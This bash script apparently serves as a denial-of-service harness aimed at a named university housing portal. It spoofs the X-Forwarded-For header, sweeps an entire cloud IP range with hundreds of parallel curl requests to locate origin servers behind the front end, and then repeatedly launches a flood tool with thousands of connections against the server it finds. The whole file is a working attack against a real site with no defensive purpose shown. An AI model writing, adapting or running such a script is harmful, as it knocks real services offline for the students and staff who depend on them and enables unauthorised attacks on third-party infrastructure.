#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
export H=deakin.starrezhousing.com
ulimit -n 65535 2>/dev/null

probe() {
  local c l
  c=$(curl -sk -o /dev/null -m 5 -w '%{http_code}' --resolve "$H:443:$1" \
    -H "X-Forwarded-For: 49.1.2.3" "https://$H/StarRezPortalX/")
  [ "$c" = 429 ] && return 0
  l=$(curl -sk -o /dev/null -m 5 -D - --resolve "$H:443:$1" \
    -H "X-Forwarded-For: 49.1.2.3" "https://$H/StarRezPortalX/" \
    | grep -i '^location:' | tr -d "\r")
  case "$l" in "location: /StarRezPortalX/"*) return 0 ;; *) return 1 ;; esac
}

hunt() {
  seq 0 65535 | awk '{printf "20.44.%d.%d\n", int($1/256), $1%256}' \
  | xargs -P 400 -I{} sh -c 'l=$(curl -sk --resolve "$H:443:{}" -o /dev/null -m 2 -D - -H "X-Forwarded-For: 49.1.2.3" "https://$H/StarRezPortalX/" | grep -i "^location:" | tr -d "\r"); case "$l" in *StarRezPortalX*) echo {} | tee -a hunt.txt;; esac' >/dev/null 2>&1
}

while :; do
  ip=""
  while read -r cand; do
    [ -z "$cand" ] && continue
    if probe "$cand"; then ip=$cand; break; fi
  done < <(sort -u live.txt 2>/dev/null | shuf)

  if [ -z "$ip" ]; then
    echo "$(date +%T) nothing live, hunting"
    hunt
    cat hunt.txt >> live.txt 2>/dev/null
    sort -u live.txt -o live.txt
    sleep 3
    continue
  fi

  echo "$(date +%T) -> $ip"
  echo "$ip" > current
  "$HOME/Work/tester/.venv/bin/python3" ../../flood.py --host "$H" -b current -c 3000 -d 1800 -s 100 --ramp 0.5 \
    --post-ratio 0.35 --token-ttl 900 --timeout 90 --close-ratio 0.6 --no-follow
  sleep 2
done
